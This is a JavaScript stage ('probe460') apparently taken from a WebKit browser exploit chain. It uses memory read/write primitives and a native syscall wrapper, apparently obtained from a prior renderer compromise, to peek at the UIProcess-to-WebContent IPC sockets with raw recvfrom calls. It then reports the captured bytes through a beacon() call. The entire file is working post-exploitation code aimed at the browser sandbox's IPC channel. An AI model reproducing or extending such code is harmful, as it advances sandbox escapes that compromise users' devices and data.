// probe460 — peek the WebKit IPC sockets (fd 3/5) without consuming.
// probe459 found connected fds 3 and 5 (getpeername=0). The browser audit says
// UIProcess<->WebContent IPC is a Unix stream socketpair with a header
// u16 name@+0, u64 destinationID@+8. Use recv(MSG_PEEK|MSG_DONTWAIT) to read
// pending bytes without desyncing the stream.
// Rounds: 0 trigger + sleep | 1 peek fd3 | 2 peek fd5 | 3 summary
const SYS = { recvfrom: 29, nanosleep: 240 };
const MSG_PEEK = 0x2, MSG_DONTWAIT = 0x80;
let buf = 0, ts = 0, n3 = -2, n5 = -2;
function poc_prepare() {
  buf = malloc(0x200); ts = malloc(16);
  write64(ts, 0n); write64(ts + 8, 80000000n);
  try { if (typeof window !== 'undefined') { window.find('A'); window.focus(); } } catch (e) {}
  globalThis.POC_ROUNDS = 4;
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [{ rax: SYS.nanosleep, address: t.syscall_wrapper, args: [ts, 0], tag: 'wait' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1 || R === 2) {
    const fd = R === 1 ? 3 : 5;
    for (let i = 0; i < 0x200; i++) write8(buf + i, 0);
    return [{ rax: SYS.recvfrom, address: t.syscall_wrapper, args: [fd, buf, 0x200, MSG_PEEK | MSG_DONTWAIT, 0, 0], tag: 'pk' + fd }, { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  return [{ address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const n = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  if (R === 0) return false;
  if (R === 1 || R === 2) {
    const fd = R === 1 ? 3 : 5;
    const ret = n(v[1]);
    let hex = '';
    try { if (ret > 0) hex = hex_bytes(read_memory(buf, Math.min(ret, 0x40), 'pk')); } catch (e) {}
    if (R === 1) n3 = ret; else n5 = ret;
    beacon('P460F' + fd, `ret=${ret}|hex=${hex}`);
    return false;
  }
  beacon('P460', `fd3=${n3}|fd5=${n5}`);
  return false;
}
function poc_finish() {}
